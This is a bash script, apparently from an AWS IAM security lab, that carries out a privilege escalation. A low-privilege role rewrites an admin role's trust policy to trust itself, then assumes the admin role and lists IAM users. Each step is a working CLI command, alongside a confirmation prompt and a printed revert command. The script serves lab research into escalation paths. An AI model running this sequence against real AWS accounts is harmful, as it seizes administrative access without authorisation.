#!/usr/bin/env bash
# S3 attack: a role rewrites ANOTHER role's trust policy to add itself as a trusted principal,
# then assumes that role. See scenarios/GROUND_TRUTH.md for the path.
#
# THIS SCRIPT ALSO SETTLES A GENUINE OPEN QUESTION, rather than assuming an answer:
# does iam:UpdateAssumeRolePolicy alone let lab-s3-start assume lab-s3-admin, or does
# lab-s3-start ALSO need its own identity-based sts:AssumeRole permission (which it does NOT
# have here)? Sources disagree on the same-account case. lab-s3-start in this lab has ONLY
# iam:UpdateAssumeRolePolicy on lab-s3-admin, nothing else, so this is a clean test of exactly
# that question. Step 4 below reports which answer this account gives.
#
# What it does:
#   1. Assumes lab-s3-start.
#   2. Confirms it is first denied when trying to assume lab-s3-admin.
#   3. As lab-s3-start, appends itself as a trusted principal to lab-s3-admin's trust policy
#      (keeping the original EC2-service statement, the way a careful attacker would).
#   4. Retries assuming lab-s3-admin as lab-s3-start (IAM is eventually consistent; S1 needed a
#      retry too). Reports PASS or FAIL for the open question above.
#   5. If it worked, proves full escalation: as lab-s3-admin, calls iam:ListUsers.
#   6. Prints the exact revert command (never run automatically).
set -euo pipefail

region=${AWS_REGION:-us-east-1}
account_id=$(aws sts get-caller-identity --query Account --output text)
start_role_arn="arn:aws:iam::${account_id}:role/lab-s3-start"
admin_role_name="lab-s3-admin"
admin_role_arn="arn:aws:iam::${account_id}:role/${admin_role_name}"

echo "Account:        $account_id"
echo "Attacking role: $start_role_arn"
echo "Target role:    $admin_role_arn"
echo
read -r -p "This will rewrite lab-s3-admin's trust policy in YOUR lab account. Continue? [y/N] " ans
[[ "$ans" == "y" || "$ans" == "Y" ]] || { echo "aborted"; exit 1; }

echo "== Step 1: assume lab-s3-start =="
creds=$(aws sts assume-role --role-arn "$start_role_arn" --role-session-name s3-attack \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text)
read -r ak sk st <<<"$creds"
export AWS_ACCESS_KEY_ID=$ak AWS_SECRET_ACCESS_KEY=$sk AWS_SESSION_TOKEN=$st
echo "ok: assumed $start_role_arn"

echo "== Step 2: before escalation, confirm lab-s3-start cannot assume lab-s3-admin =="
if aws sts assume-role --role-arn "$admin_role_arn" --role-session-name baseline-check >/dev/null 2>&1; then
  echo "WARNING: lab-s3-start can already assume lab-s3-admin before the attack. Investigate before continuing."
else
  echo "ok: denied, as expected"
fi

echo "== Step 3: rewrite lab-s3-admin's trust policy to also trust lab-s3-start =="
new_trust=$(cat <<EOF
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "Ec2Assume",
      "Effect": "Allow",
      "Principal": { "Service": "ec2.amazonaws.com" },
      "Action": "sts:AssumeRole"
    },
    {
      "Sid": "EscalatedTrust",
      "Effect": "Allow",
      "Principal": { "AWS": "${start_role_arn}" },
      "Action": "sts:AssumeRole"
    }
  ]
}
EOF
)
aws iam update-assume-role-policy --role-name "$admin_role_name" --policy-document "$new_trust"
echo "ok: trust policy updated"

echo "== Step 4: retry assuming lab-s3-admin as lab-s3-start (this is the open question) =="
# lab-s3-start's OWN identity policy grants only iam:UpdateAssumeRolePolicy, nothing else: no
# sts:AssumeRole statement of any kind. If this succeeds, the trust policy alone was sufficient
# for a same-account assume. If it keeps failing after retries, a separate sts:AssumeRole grant
# on the caller's own identity policy is also required, at least in this account.
admin_creds=""
for i in 1 2 3 4 5 6; do
  if out=$(aws sts assume-role --role-arn "$admin_role_arn" --role-session-name s3-escalated \
    --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text 2>/tmp/s3_err); then
    admin_creds=$out
    break
  fi
  echo "  not yet (attempt $i/6): $(tail -1 /tmp/s3_err)"
  sleep 10
done
rm -f /tmp/s3_err

if [ -n "$admin_creds" ]; then
  echo
  echo "RESULT: trust-policy rewrite ALONE was sufficient. lab-s3-start needed no sts:AssumeRole"
  echo "        grant of its own to assume lab-s3-admin in this account."
  read -r aak ask ast <<<"$admin_creds"
  export AWS_ACCESS_KEY_ID=$aak AWS_SECRET_ACCESS_KEY=$ask AWS_SESSION_TOKEN=$ast
  echo
  echo "== Step 5: prove full escalation: list IAM users AS lab-s3-admin =="
  aws iam list-users --region "$region" --query 'Users[].UserName' --output text
  echo "ESCALATION CONFIRMED."
else
  echo
  echo "RESULT: still denied after ~60s. In this account, lab-s3-start could rewrite the trust"
  echo "        policy but could NOT then assume the role: it also needs its own sts:AssumeRole"
  echo "        permission, which this scenario does not grant it. That is a real, useful finding"
  echo "        (it contradicts PMapper's edge for this path) -- record it, do not add the extra"
  echo "        permission just to force a pass."
fi

unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
echo
echo "== Done. To revert, run: =="
echo "  attacks/revert_trust_policy.sh lab-s3-admin attacks/fixtures/s3_admin_original_trust.json"
